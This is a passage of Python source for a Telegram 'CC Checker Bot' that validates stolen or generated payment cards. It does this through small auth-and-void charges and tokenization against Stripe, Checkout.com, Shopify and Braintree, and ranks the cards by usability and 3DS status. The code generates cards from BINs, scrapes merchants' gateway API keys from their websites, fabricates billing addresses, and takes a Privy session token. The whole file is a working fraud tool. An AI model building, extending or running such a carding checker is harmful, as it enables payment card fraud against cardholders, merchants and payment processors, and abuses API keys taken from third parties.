                # Read 3DS support from PM card object
                card_obj  = resp.get("card",{}) or {}
                tds_usage = card_obj.get("three_d_secure_usage",{}) or {}
                supported = tds_usage.get("supported", False)
                tds_label = "🔵 3DS Supported" if supported else "🟢 No 3DS"
                detail = parse_stripe_3ds(resp)  # PM response — will hit Path C
                if not detail["is_3ds"] and supported:
                    detail = {
                        "is_3ds":True,"ds_version":"supported","flow":"pm_flag",
                        "label":tds_label,"acs_url":None,"ds2_detail":None,"raw_action":None,
                    }
                return {
                    "tier":       "LIVE",
                    "msg":        f"Tokenized ✅ | {tds_label}",
                    "gateway":    "Stripe PK",
                    "3ds_detail": detail,
                }
            err  = resp.get("error",{})
            code = err.get("code","")
            msg  = err.get("message","unknown")[:60]
            if code in STRIPE_LIVE_CODES:
                return {"tier":"LIVE","msg":msg,"gateway":"Stripe PK","3ds_detail":None}
            if code in STRIPE_DEAD_CODES:
                return {"tier":"DEAD","msg":msg,"gateway":"Stripe PK","3ds_detail":None}
            return {"tier":"UNKNOWN","msg":msg,"gateway":"Stripe PK","3ds_detail":None}
    except asyncio.TimeoutError:
        return {"tier":"UNKNOWN","msg":"Timeout","gateway":"Stripe PK","3ds_detail":None}
    except Exception as e:
        return {"tier":"UNKNOWN","msg":str(e)[:40],"gateway":"Stripe PK","3ds_detail":None}

# ═══════════════════════════════════════════════════════════════════
# SHOPIFY — VAULT + CHECKOUT (FIXED)
# ═══════════════════════════════════════════════════════════════════
SHOPIFYCS_VAULT_URL = "https://elb.deposit.shopifycs.com/sessions"

async def _vault_card_shopify(
    session: aiohttp.ClientSession,
    card:    dict,
    addr:    dict,
) -> str | None:
    """
    Real Shopify card vault via shopifycs.com.
    Returns vault session_id on success.
    """
    payload = {
        "credit_card": {
            "number":             card["card"],
            "first_name":         addr["name"].split()[0],
            "last_name":          addr["name"].split()[-1],
            "month":              int(card["month"]),
            "year":               int("20" + card["year"]),
            "verification_value": card["cvv"],
        }
    }
    try:
        async with session.post(
            SHOPIFYCS_VAULT_URL,
            json=payload,
            headers={
                "Content-Type": "application/json",
                "User-Agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0",
                "Accept":       "application/json",
                "Origin":       "https://checkout.shopify.com",
                "Referer":      "https://checkout.shopify.com/",
            },
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            if r.status == 200:
                data = await r.json()
                return data.get("id")
    except Exception:
        pass
    return None

async def _discover_shopify(session: aiohttp.ClientSession) -> tuple[str,str] | None:
    headers = {"User-Agent": "Mozilla/5.0"}
    for store_url in SHOPIFY_STORES:
        try:
            async with session.get(
                f"{store_url}/meta.json", headers=headers,
                timeout=aiohttp.ClientTimeout(total=6),
            ) as r:
                if r.status != 200:
                    continue
                meta   = await r.json()
                domain = meta.get("myshopify_domain","")
                if not domain:
                    continue
            async with session.get(
                store_url, headers=headers, timeout=aiohttp.ClientTimeout(total=8),
            ) as r:
                if r.status != 200:
                    continue
                text = await r.text()
                for pat in GATEWAY_KEY_PATTERNS["shopify_token"]:
                    m = re.search(pat, text)
                    if m:
                        token = (m.group(1) if m.lastindex else m.group(0)).strip("\"' ")
                        if re.match(r'^[a-f0-9]{32}$', token):
                            return token, domain
        except Exception:
            continue
    return None

async def gw_shopify(session: aiohttp.ClientSession, card: dict) -> dict:
    global cached_keys
    token  = cached_keys.get("shopify_token")
    domain = cached_keys.get("shopify_domain")

    if not token or not domain:
        result = await _discover_shopify(session)
        if not result:
            return {"tier":"NO_KEY","msg":"No Shopify token found","gateway":"Shopify","3ds_detail":None}
        token, domain = result
        cached_keys["shopify_token"]  = token
        cached_keys["shopify_domain"] = domain

    endpoint = f"https://{domain}/api/2023-10/graphql.json"
    gql_headers = {
        "X-Shopify-Storefront-Access-Token": token,
        "Content-Type": "application/json",
        "User-Agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0",
    }
    addr = fake_address("US")

    # Step 1 — vault card at shopifycs.com (real session_id)
    vault_id = await _vault_card_shopify(session, card, addr)
    if not vault_id:
        return {"tier":"UNKNOWN","msg":"shopifycs vault failed","gateway":"Shopify","3ds_detail":None}

    # Step 2 — create checkout
    fn, ln = addr["name"].split()[0], addr["name"].split()[-1]
    create_q = f"""
    mutation {{
      checkoutCreate(input: {{
        lineItems: [],
        email: "test@{fn.lower()}{random.randint(100,999)}.com",
        shippingAddress: {{
          firstName: "{fn}", lastName: "{ln}",
          address1: "{addr['address']}", city: "{addr['city']}",
          province: "{addr['state']}", country: "US", zip: "{addr['zip']}"
        }}
      }}) {{
        checkout {{ id webUrl totalPriceV2 {{ amount currencyCode }} }}
        checkoutUserErrors {{ code field message }}
      }}
    }}
    """
    try:
        async with session.post(
            endpoint, json={"query": create_q}, headers=gql_headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp    = await r.json()
            co_data = (resp.get("data",{}).get("checkoutCreate",{}) or {})
            errors  = co_data.get("checkoutUserErrors",[])
            checkout = co_data.get("checkout")
            if errors or not checkout:
                err_msg = errors[0]["message"] if errors else "No checkout object"
                return {"tier":"UNKNOWN","msg":err_msg[:60],"gateway":"Shopify","3ds_detail":None}
            checkout_id = checkout["id"]

        # Step 3 — complete with real vault_id
        idem = str(uuid.uuid4())
        pay_q = f"""
        mutation {{
          checkoutCompleteWithCreditCardV2(
            checkoutId: "{checkout_id}"
            payment: {{
              paymentAmountV2: {{ amount: "0.00", currencyCode: USD }}
              idempotencyKey: "{idem}"
              billingAddress: {{
                firstName: "{fn}", lastName: "{ln}",
                address1: "{addr['address']}", city: "{addr['city']}",
                province: "{addr['state']}", country: "US", zip: "{addr['zip']}"
              }}
              vaultId: "{vault_id}"
            }}
          ) {{
            payment {{ id ready errorMessage checkout {{ id }} }}
            checkoutUserErrors {{ code field message }}
          }}
        }}
        """
        async with session.post(
            endpoint, json={"query": pay_q}, headers=gql_headers,
            timeout=aiohttp.ClientTimeout(total=12),
        ) as r:
            resp   = await r.json()
            result = (resp.get("data",{}).get("checkoutCompleteWithCreditCardV2",{}) or {})
            errs   = result.get("checkoutUserErrors",[])
            pay    = result.get("payment",{}) or {}

            if pay.get("ready"):
                return {"tier":"CHARGED","msg":"Shopify Checkout ✅","gateway":"Shopify","3ds_detail":None}

            err_msg = pay.get("errorMessage","") or ""
            if errs:
                err_msg = errs[0].get("message","unknown")

            # Step 4 — poll payment.ready (3 attempts, 1s apart)
            pay_id = pay.get("id","")
            if pay_id and not err_msg:
                poll_q = '{ node(id: "%s") { ... on Payment { ready errorMessage } } }' % pay_id
                for _ in range(3):
                    await asyncio.sleep(1)
                    try:
                        async with session.post(
                            endpoint, json={"query": poll_q}, headers=gql_headers,
                            timeout=aiohttp.ClientTimeout(total=5),
                        ) as pr:
                            pd   = await pr.json()
                            node = (pd.get("data",{}).get("node",{}) or {})
                            if node.get("ready"):
                                return {"tier":"CHARGED","msg":"Shopify Checkout ✅","gateway":"Shopify","3ds_detail":None}
                            err_msg = node.get("errorMessage","") or err_msg
                            if err_msg:
                                break
                    except Exception:
                        break

            # Classify
            el = err_msg.lower()
            if any(x in el for x in ["3d","authentication required","challenge","secure","3ds","enrollment"]):
                d = {"is_3ds":True,"ds_version":"3DS","flow":"shopify_3ds",
                     "label":"🔵 Shopify 3DS Challenge","acs_url":None,"ds2_detail":None,"raw_action":None}
                return {"tier":"REQUIRES_3DS","msg":err_msg[:60],"gateway":"Shopify","3ds_detail":d}
            if any(x in el for x in ["declined","insufficient","do not honor","not honored","restricted"]):
                return {"tier":"LIVE","msg":err_msg[:60],"gateway":"Shopify","3ds_detail":None}
            if any(x in el for x in ["invalid","expired","number","cvc","cvv","security code","wrong"]):
                return {"tier":"DEAD","msg":err_msg[:60],"gateway":"Shopify","3ds_detail":None}

            return {"tier":"UNKNOWN","msg":(err_msg or "No clear result")[:60],"gateway":"Shopify","3ds_detail":None}

    except asyncio.TimeoutError:
        return {"tier":"UNKNOWN","msg":"Timeout","gateway":"Shopify","3ds_detail":None}
    except Exception as e:
        return {"tier":"UNKNOWN","msg":str(e)[:40],"gateway":"Shopify","3ds_detail":None}

# ═══════════════════════════════════════════════════════════════════
# CHAOS AUTH — CHECKOUT.COM GATEWAY
# ═══════════════════════════════════════════════════════════════════
# Checkout.com API — full auth flow with 3DS detection
# pk_ = public key (tokenize only)
# sk_ = secret key (charge/auth)
CKO_API_BASE    = "https://api.checkout.com"
CKO_SANDBOX_BASE = "https://api.sandbox.checkout.com"

async def _cko_tokenize(
    session: aiohttp.ClientSession,
    card:    dict,
    pk:      str,
) -> dict:
    """
    Checkout.com token creation using public key.
    Returns token string on success.
    """
    headers = {
        "Authorization": f"Bearer {pk}",
        "Content-Type":  "application/json",
    }
    payload = {
        "type":         "card",
        "number":       card["card"],
        "expiry_month": int(card["month"]),
        "expiry_year":  int("20" + card["year"]),
        "cvv":          card["cvv"],
    }
    base = CKO_SANDBOX_BASE if "test" in pk else CKO_API_BASE
    try:
        async with session.post(
            f"{base}/tokens",
            json=payload, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            body = await r.json()
            return {"status": r.status, "body": body, "token": body.get("token")}
    except Exception as e:
        return {"status": 0, "body": {}, "token": None, "error": str(e)}

async def gw_chaos(session: aiohttp.ClientSession, card: dict) -> dict:
    """
    Chaos Auth = Checkout.com full auth pipeline:
    1. Tokenize card via /tokens (pk)
    2. Create payment via /payments (sk) — $1 USD, auth-only
    3. Parse 3DS signal from payment response (_links.redirect or requires_action)
    4. Void auth immediately if approved
    """
    sk = cached_keys.get("chaos_sk")
    pk = cached_keys.get("chaos_pk")

    if not sk and not pk:
        return {"tier":"NO_KEY","msg":"No Chaos/CKO key","gateway":"Chaos Auth","3ds_detail":None}

    addr = fake_address("US")

    # ── Step 1: Tokenize (pk) ─────────────────────────────────────
    cko_token = None
    if pk:
        tok_result = await _cko_tokenize(session, card, pk)
        cko_token  = tok_result.get("token")

    if not sk:
        # pk-only: return tokenize result
        if cko_token:
            return {
                "tier":    "LIVE",
                "msg":     f"Tokenized ✅ | tok={cko_token[:20]}...",
                "gateway": "Chaos Auth (PK)",
                "3ds_detail": None,
            }
        return {"tier":"DEAD","msg":"Tokenize failed","gateway":"Chaos Auth (PK)","3ds_detail":None}

    # ── Step 2: Create payment (sk) ───────────────────────────────
    base = CKO_SANDBOX_BASE if "test" in sk else CKO_API_BASE
    headers = {
        "Authorization": f"Bearer {sk}",
        "Content-Type":  "application/json",
    }

    # Build source — prefer token, fallback to raw card
    if cko_token:
        source = {"type": "token", "token": cko_token}
    else:
        source = {
            "type":         "card",
            "number":       card["card"],
            "expiry_month": int(card["month"]),
            "expiry_year":  int("20" + card["year"]),
            "cvv":          card["cvv"],
            "name":         addr["name"],
            "billing_address": {
                "address_line1": addr["address"],
                "city":          addr["city"],
                "state":         addr["state"],
                "zip":           addr["zip"],
                "country":       "US",
            },
        }

    pay_payload = {
        "source":               source,
        "amount":               100,            # $1.00 USD (in cents)
        "currency":             "USD",
        "capture":              False,          # auth-only, don't capture
        "reference":            str(uuid.uuid4())[:8],
        "description":          "Order",
        "3ds":                  {"enabled": True},   # request 3DS check
        "success_url":          "https://example.com/success",
        "failure_url":          "https://example.com/failure",
        "customer": {
            "email": f"{addr['name'].replace(' ','').lower()}@example.com",
            "name":  addr["name"],
        },
        "billing_descriptor": {"name": "STORE", "city": addr["city"]},
    }

    try:
        async with session.post(
            f"{base}/payments",
            json=pay_payload, headers=headers,
            timeout=aiohttp.ClientTimeout(total=15),
        ) as r:
            body    = await r.json()
            status  = body.get("status","")           # Authorized, Pending, Declined
            links   = body.get("_links",{}) or {}
            pay_id  = body.get("id","")

            # ── 3DS triggered ─────────────────────────────────────
            # CKO returns status=Pending + _links.redirect for 3DS
            if status == "Pending" and "redirect" in links:
                redirect_url = (links.get("redirect",{}) or {}).get("href","")
                # Try to detect 3DS version from URL hint
                ver = "3DS2" if "3ds2" in redirect_url.lower() else "3DS1"
                d = {
                    "is_3ds":     True,
                    "ds_version": ver,
                    "flow":       "redirect",
                    "label":      f"🔵 Chaos {ver} Redirect",
                    "acs_url":    redirect_url,
                    "ds2_detail": None,
                    "raw_action": links,
                }
                return {
                    "tier":       "REQUIRES_3DS",
                    "msg":        f"🔵 {ver} | {redirect_url[:40]}...",
                    "gateway":    "Chaos Auth",
                    "3ds_detail": d,
                }

            # ── Authorized ────────────────────────────────────────
            if status == "Authorized":
                # Void immediately
                if pay_id:
                    try:
                        await session.post(
                            f"{base}/payments/{pay_id}/voids",
                            json={"reference": "void"},
                            headers=headers,
                            timeout=aiohttp.ClientTimeout(total=5),
                        )
                    except Exception:
                        pass
                return {
                    "tier":       "CHARGED",
                    "msg":        "Chaos Auth ✅ (voided)",
                    "gateway":    "Chaos Auth",
                    "3ds_detail": None,
                }

            if status == "Card Verified":
                return {"tier":"LIVE","msg":"Card Verified ✅","gateway":"Chaos Auth","3ds_detail":None}

            # ── Declined ─────────────────────────────────────────
            if status == "Declined":
                resp_code = body.get("response_code","")
                resp_summary = body.get("response_summary","unknown")[:60]

                # CKO 3DS decline codes
                # 20154 = Card declined due to 3DS Auth Required
                # 20153 = 3DS authentication required by issuer
                if resp_code in ("20154","20153","20055"):
                    d = {
                        "is_3ds":True,"ds_version":"issuer","flow":"issuer_decline",
                        "label":f"🔵 Issuer 3DS ({resp_code})","acs_url":None,
                        "ds2_detail":None,"raw_action":None,
                    }
                    return {"tier":"REQUIRES_3DS","msg":f"🔵 Issuer 3DS ({resp_summary})","gateway":"Chaos Auth","3ds_detail":d}

                # Live decline codes (card valid, bank declined for other reasons)
                # 20005=Do not honor, 20051=Insufficient funds, 20062=Restricted card
                live_codes = {"20005","20051","20062","20065","20091","20096","20012"}
                dead_codes = {"20006","20014","20056","20061","20085","200N7","20006"}
                if resp_code in live_codes:
                    return {"tier":"LIVE","msg":resp_summary,"gateway":"Chaos Auth","3ds_detail":None}
                if resp_code in dead_codes:
                    return {"tier":"DEAD","msg":resp_summary,"gateway":"Chaos Auth","3ds_detail":None}

                return {"tier":"UNKNOWN","msg":f"{resp_code} {resp_summary}","gateway":"Chaos Auth","3ds_detail":None}

            # Fallback
            return {"tier":"UNKNOWN","msg":f"status={status}","gateway":"Chaos Auth","3ds_detail":None}

    except asyncio.TimeoutError:
        return {"tier":"UNKNOWN","msg":"Timeout","gateway":"Chaos Auth","3ds_detail":None}
    except Exception as e:
        return {"tier":"UNKNOWN","msg":str(e)[:40],"gateway":"Chaos Auth","3ds_detail":None}

# ═══════════════════════════════════════════════════════════════════
# BRAINTREE
# ═══════════════════════════════════════════════════════════════════
async def gw_braintree(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("braintree")
    if not key:
        return {"tier":"NO_KEY","msg":"No Key","gateway":"Braintree","3ds_detail":None}
    gql = """
    mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
      tokenizeCreditCard(input: $input) {
        paymentMethod {
          id
          details { ... on CreditCardDetails {
            last4 cardType
            threeDSecureInfo { enrolled liabilityShifted liabilityShiftPossible }
          }}
        }
      }
    }
    """
    variables = {"input": {"creditCard": {
        "number":          card["card"],
        "expirationMonth": card["month"],
        "expirationYear":  "20" + card["year"],
        "cvv":             card["cvv"],
    }}}
    headers = {
        "Authorization":     f"Bearer {key}",
        "Braintree-Version": "2018-05-10",
        "Content-Type":      "application/json",
    }
    try:
        async with session.post(
            "https://payments.braintree-api.com/graphql",
            json={"query": gql, "variables": variables},
            headers=headers, timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if "errors" in resp:
                msg  = resp["errors"][0].get("message","unknown")
                tier = "DEAD" if any(x in msg.lower() for x in ["invalid","expired","luhn"]) else "UNKNOWN"
                return {"tier":tier,"msg":msg[:60],"gateway":"Braintree","3ds_detail":None}
            pm = ((resp.get("data") or {}).get("tokenizeCreditCard",{}) or {}).get("paymentMethod")
            if pm:
                details  = (pm.get("details",{}) or {})
                tds_info = details.get("threeDSecureInfo",{}) or {}
                enrolled = tds_info.get("enrolled", False)
                d = None
                if enrolled:
                    d = {
                        "is_3ds":True,"ds_version":"Braintree","flow":"enrolled",
                        "label":"🔵 BT 3DS Enrolled","acs_url":None,"ds2_detail":None,"raw_action":tds_info,
                    }
                return {
                    "tier":       "LIVE" if not enrolled else "REQUIRES_3DS",
                    "msg":        f"Tokenized ✅ | {'3DS Enrolled' if enrolled else 'No 3DS'}",
                    "gateway":    "Braintree",
                    "3ds_detail": d,
                }
            return {"tier":"UNKNOWN","msg":"No data","gateway":"Braintree","3ds_detail":None}
    except asyncio.TimeoutError:
        return {"tier":"UNKNOWN","msg":"Timeout","gateway":"Braintree","3ds_detail":None}
    except Exception as e:
        return {"tier":"UNKNOWN","msg":str(e)[:40],"gateway":"Braintree","3ds_detail":None}

# ═══════════════════════════════════════════════════════════════════
# RUN ALL GATEWAYS
# ═══════════════════════════════════════════════════════════════════
GW_FUNCS = {
    "stripe_sk":  gw_stripe_sk,
    "stripe_pk":  gw_stripe_pk,
    "chaos":      gw_chaos,
    "shopify":    gw_shopify,
    "braintree":  gw_braintree,
}

async def run_all_gateways(card: dict) -> dict:
    async with aiohttp.ClientSession() as session:
        # Also add Privy if session token available
        tasks = {gw_id: GW_FUNCS[gw_id](session, card) for gw_id in GW_FUNCS}
        if privy_token:
            tasks["privy"] = privy_3ds_lookup(session, card, privy_token)
        results = await asyncio.gather(*tasks.values(), return_exceptions=True)

    best_tier = "DEAD"
    rows      = []
    for (gw_id, _), result in zip(tasks.items(), results):
        r = result if not isinstance(result, Exception) else \
            {"tier":"UNKNOWN","msg":"Error","gateway":gw_id,"3ds_detail":None}
        rows.append(r)
        if TIER_RANK.get(r["tier"],0) > TIER_RANK.get(best_tier,0):
            best_tier = r["tier"]

    # 3DS consensus — if any gateway says 3DS, upgrade non-VBV LIVE to 3DS
    any_3ds  = any(r["tier"] == "REQUIRES_3DS" for r in rows)
    any_live = any(r["tier"] in ("LIVE","CHARGED") for r in rows)

    lines = ["**🌐 Gateway Results:**"]
    for r in rows:
        icon   = TIER_ICONS.get(r["tier"],"⚠️")
        gw     = r.get("gateway","?")
        msg    = r.get("msg","?")
        d      = r.get("3ds_detail")
        ds_tag = f" `[{d['ds_version']}]`" if d and d.get("ds_version") else ""
        lines.append(f"`{gw:<18}` {icon}{ds_tag} `{msg}`")

    return {
        "best_tier": best_tier,
        "results":   rows,
        "any_3ds":   any_3ds,
        "any_live":  any_live,
        "text":      "\n".join(lines),
    }

# ═══════════════════════════════════════════════════════════════════
# CC PARSING
# ═══════════════════════════════════════════════════════════════════
def parse_cc_input(text: str) -> dict | None:
    parts   = re.split(r"[|\s/]+", text.strip())
    cleaned = re.sub(r"[\s\-]","", parts[0]) if parts else ""
    if not cleaned.isdigit() or not (13 <= len(cleaned) <= 19):
        return None
    return {
        "card":  cleaned,
        "month": parts[1] if len(parts) > 1 else "??",
        "year":  parts[2] if len(parts) > 2 else "??",
        "cvv":   parts[3] if len(parts) > 3 else "???",
    }

def parse_bulk_cc_input(text: str) -> list[dict]:
    cards = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parsed = parse_cc_input(line)
        if parsed:
            cards.append(parsed)
    return cards

# ═══════════════════════════════════════════════════════════════════
# RESULT BUILDER
# ═══════════════════════════════════════════════════════════════════
def build_result(
    parsed:    dict,
    luhn:      bool,
    bin_data:  dict,
    gw_result: dict | None = None,
    addr:      dict | None = None,
) -> str:
    card         = parsed["card"]
    b            = bin_data
    country_code = b.get("country",{}).get("alpha2","US")
    if addr is None:
        addr = fake_address(country_code)

    best_tier  = gw_result["best_tier"] if gw_result else "UNKNOWN"
    tier_icon  = TIER_ICONS.get(best_tier,"⚠️")
    vbv_status = check_vbv(card, b)

    # Collect 3DS details from all gateways
    any_3ds = gw_result.get("any_3ds", False) if gw_result else False
    ds_details = []
    if gw_result:
        for r in gw_result.get("results",[]):
            d = r.get("3ds_detail")
            if d and d.get("is_3ds"):
                ver = d.get("ds_version","?")
                flw = d.get("flow","")
                gw  = r.get("gateway","?")
                ds_details.append(f"`{gw}` → {ver} ({flw})")

    lines = [
        f"{tier_icon} **{best_tier}** | 💳 `{card[:6]}{'x'*(len(card)-10)}{card[-4:]}`\n",
        f"**Luhn:** {'✅ Valid' if luhn else '❌ Invalid'}",
        f"**3DS/VBV:** {vbv_label(vbv_status)}",
        f"**Brand:** {b.get('brand', detect_brand(card))}",
        f"**Scheme:** {b.get('scheme','?').upper()}",
        f"**Type:** {b.get('type','?').capitalize()}",
        f"**Prepaid:** {'Yes' if b.get('prepaid') else 'No'}\n",
        f"**Expiry:** {parsed['month']}/{parsed['year']} | **CVV:** {parsed['cvv']}\n",
        f"**Bank:** {b.get('bank',{}).get('name','?')}",
        f"**Country:** {b.get('country',{}).get('emoji','')} "
            f"{b.get('country',{}).get('name','?')} "
            f"({b.get('country',{}).get('currency','?')})\n",
    ]

    if ds_details:
        lines.append("**🔵 3DS Details:**")
        for d in ds_details:
            lines.append(d)
        lines.append("")

    lines += [
        "**📍 Fake Billing Address:**",
        f"`Name:    {addr['name']}`",
        f"`Address: {addr['address']}`",
        f"`City:    {addr['city']}, {addr['state']}`",
        f"`ZIP:     {addr['zip']}`",
        f"`Country: {addr['country']}`",
        f"`Phone:   {addr['phone']}`",
    ]

    if gw_result:
        lines.append("")
        lines.append(gw_result["text"])

    return "\n".join(lines)

# ═══════════════════════════════════════════════════════════════════
# KEYBOARDS
# ═══════════════════════════════════════════════════════════════════
def main_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔍 Check CC",   callback_data="menu_chk"),
            InlineKeyboardButton("📋 Bulk Check", callback_data="menu_bulk"),
        ],
        [
            InlineKeyboardButton("⚙️ Generate",   callback_data="menu_gen"),
            InlineKeyboardButton("🤖 Auto Mode",  callback_data="menu_auto"),
        ],
        [
            InlineKeyboardButton("🔄 Scrape Keys", callback_data="menu_scrape"),
            InlineKeyboardButton("🔑 Privy Setup", callback_data="menu_privy"),
        ],
        [
            InlineKeyboardButton("ℹ️ Help", callback_data="menu_help"),
        ],
    ])

def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="menu_main")]])

# ═══════════════════════════════════════════════════════════════════
# /start
# ═══════════════════════════════════════════════════════════════════
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global privy_token
    user_state.pop(update.effective_user.id, None)
    privy_status = "✅ Active" if privy_token else "❌ Not set"
    text = (
        "👾 *CC Checker Bot v5*\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "💚 CHARGED — Auth/$1 success\n"
        "✅ LIVE    — Tokenized, non-VBV\n"
        "🔵 3DS     — 3DS challenge triggered\n"
        "❌ DEAD    — Declined / invalid\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔑 Privy: {privy_status}\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Neeche se option choose karo 👇"
    )
    if update.message:
        await update.message.reply_text(text, parse_mode="Markdown", reply_markup=main_menu())
    else:
        await update.callback_query.edit_message_text(text, parse_mode="Markdown", reply_markup=main_menu())

# ═══════════════════════════════════════════════════════════════════
# /privy — set Privy session token
# ═══════════════════════════════════════════════════════════════════
async def cmd_privy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global privy_token
    if ctx.args:
        tok = ctx.args[0].strip()
        # Verify token
        async with aiohttp.ClientSession() as sess:
            result = await privy_get_user(sess, tok)
        if result["status"] == 200:
            privy_token = tok
            user = result["body"]
            linked = user.get("linked_accounts",[])
            await update.message.reply_text(
                f"✅ *Privy session set!*\n\n"
                f"User ID: `{user.get('id','?')}`\n"
                f"Linked accounts: `{len(linked)}`\n"
                f"3DS lookup: *enabled*",
                parse_mode="Markdown",
            )
        else:
            await update.message.reply_text(
                f"❌ Invalid token (status {result['status']})\n"
                f"Usage: `/privy <JWT_TOKEN>`",
                parse_mode="Markdown",
            )
    else:
        user_state[update.effective_user.id] = "awaiting_privy_token"
        await update.message.reply_text(
            "🔑 *Privy Token Setup*\n\n"
            "Apna Privy JWT token bhejo.\n"
            "Format: `/privy eyJhbGc...`\n\n"
            "Ya seedha token message karo.",
            parse_mode="Markdown",
        )

# ═══════════════════════════════════════════════════════════════════
# BUTTON HANDLER
# ═══════════════════════════════════════════════════════════════════
async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global privy_token
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()

    if q.data == "menu_main":
        user_state.pop(uid, None)
        await q.edit_message_text(
            "👾 *CC Checker Bot v5*\n━━━━━━━━━━━━━━━━━━━━━\nNeeche se option choose karo 👇",
            parse_mode="Markdown", reply_markup=main_menu(),
        )

    elif q.data == "menu_chk":
        user_state[uid] = "awaiting_chk"
        await q.edit_message_text(
            "🔍 *Check CC*\n\n`CC|MM|YY|CVV`\n\n"
            "✅ Luhn check\n✅ BIN info + VBV/3DS detection\n"
            "✅ Stripe SK/PK + Chaos Auth + Shopify + Braintree\n"
            "✅ Privy 3DS lookup (if session set)\n"
            "✅ Fake billing address",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_bulk":
        user_state[uid] = "awaiting_bulk"
        await q.edit_message_text(
            "📋 *Bulk Check* — har line ek card:\n\n"
            "`4111111111111111|12|26|123`\n`5500005555555559|11|27|456`\n\n"
            "Max 50 cards.",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_gen":
        user_state[uid] = "awaiting_gen"
        await q.edit_message_text(
            "⚙️ *Generate BIN*\n\nBIN bhejo (min 6 digits):\n`414720`",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_auto":
        user_state[uid] = "awaiting_auto"
        await q.edit_message_text(
            "🤖 *Auto Mode*\n\nBIN bhejo — full pipeline:\n"
            "1️⃣ 1000 CCs generate\n2️⃣ Luhn check\n3️⃣ Non-VBV filter\n"
            "4️⃣ Auto-scrape all keys\n5️⃣ Chaos + Stripe + Shopify check\n"
            "6️⃣ Privy 3DS lookup\n7️⃣ File — CHARGED + LIVE + 3DS separated",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_privy":
        user_state[uid] = "awaiting_privy_token"
        status = "✅ Active" if privy_token else "❌ Not set"
        await q.edit_message_text(
            f"🔑 *Privy Session Setup*\n\n"
            f"Status: {status}\n\n"
            f"JWT token bhejo ya\n`/privy <token>` use karo.\n\n"
            f"Token set hone ke baad 3DS lookup automatically enable ho jata hai.",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_scrape":
        await q.edit_message_text("🔄 *Scrape Keys*\n\nScraping...", parse_mode="Markdown")
        prog_msg = await q.message.reply_text("🔑 Shuru...")
        result   = await scrape_all_gateways(SCRAPE_TARGETS_DEFAULT + SCRAPE_TARGETS_EXTRA, progress_msg=prog_msg)
        keys     = result["keys"]
        key_lines = []
        for gw_id in GATEWAY_KEY_PATTERNS:
            if gw_id in keys:
                key_lines.append(f"✅ `{gw_id:<18}` → `{keys[gw_id][:22]}...`")
            else:
                key_lines.append(f"❌ `{gw_id:<18}` → Not found")
        await prog_msg.edit_text(
            f"🔑 *Scrape Result*\n\nSites: `{result['tried']}`\n\n" + "\n".join(key_lines),
            parse_mode="Markdown", reply_markup=main_menu(),
        )

    elif q.data == "menu_help":
        await q.edit_message_text(
            "ℹ️ *Help*\n━━━━━━━━━━━━━━━━━━━━━\n"
            "🔍 *Check CC* — single card, full info\n"
            "📋 *Bulk* — multi-card, 1-by-1\n"
            "⚙️ *Generate* — BIN se 1000 CCs, filtered + file\n"
            "🤖 *Auto* — full pipeline, file with tiers\n"
            "🔄 *Scrape* — manually refresh all gateway keys\n"
            "🔑 *Privy* — set Privy session for 3DS lookup\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "**Gateways:**\n"
            "`Stripe SK`  — $1 auth-only charge\n"
            "`Stripe PK`  — tokenize + 3DS flag\n"
            "`Chaos Auth` — Checkout.com auth\n"
            "`Shopify`    — vault + checkout\n"
            "`Braintree`  — tokenize + 3DS enrolled\n"
            "`Privy`      — session-based 3DS lookup\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "**3DS Flows Detected:**\n"
            "`3DS2 SDK`       — fingerprint/challenge\n"
            "`3DS1 Redirect`  — legacy ACS redirect\n"
            "`Issuer 3DS`     — decline_code auth_required\n"
            "`PM flag`        — card.three_d_secure_usage\n"
            "`Radar rule`     — Stripe Radar triggered\n"
            "`Adyen 3DS`      — RedirectShopper/Challenge\n"
            "`CKO 3DS`        — _links.redirect Pending",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

# ═══════════════════════════════════════════════════════════════════
# MESSAGE ROUTER
# ═══════════════════════════════════════════════════════════════════
async def message_router(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global privy_token
    uid   = update.effective_user.id
    text  = update.message.text.strip()
    state = user_state.get(uid)

    if state == "awaiting_privy_token":
        # treat message as token
        user_state.pop(uid, None)
        tok = text.split()[-1]  # accept "Bearer xxx" or just "xxx"
        async with aiohttp.ClientSession() as sess:
            result = await privy_get_user(sess, tok)
        if result["status"] == 200:
            privy_token = tok
            user = result["body"]
            await update.message.reply_text(
                f"✅ *Privy session set!*\n"
                f"User: `{user.get('id','?')}`\n"
                f"3DS lookup enabled.",
                parse_mode="Markdown", reply_markup=main_menu(),
            )
        else:
            await update.message.reply_text(
                f"❌ Token invalid (status {result['status']})",
                reply_markup=main_menu(),
            )
        return

    if state == "awaiting_chk":
        user_state.pop(uid, None)
        await do_check(update, text)
    elif state == "awaiting_bulk":
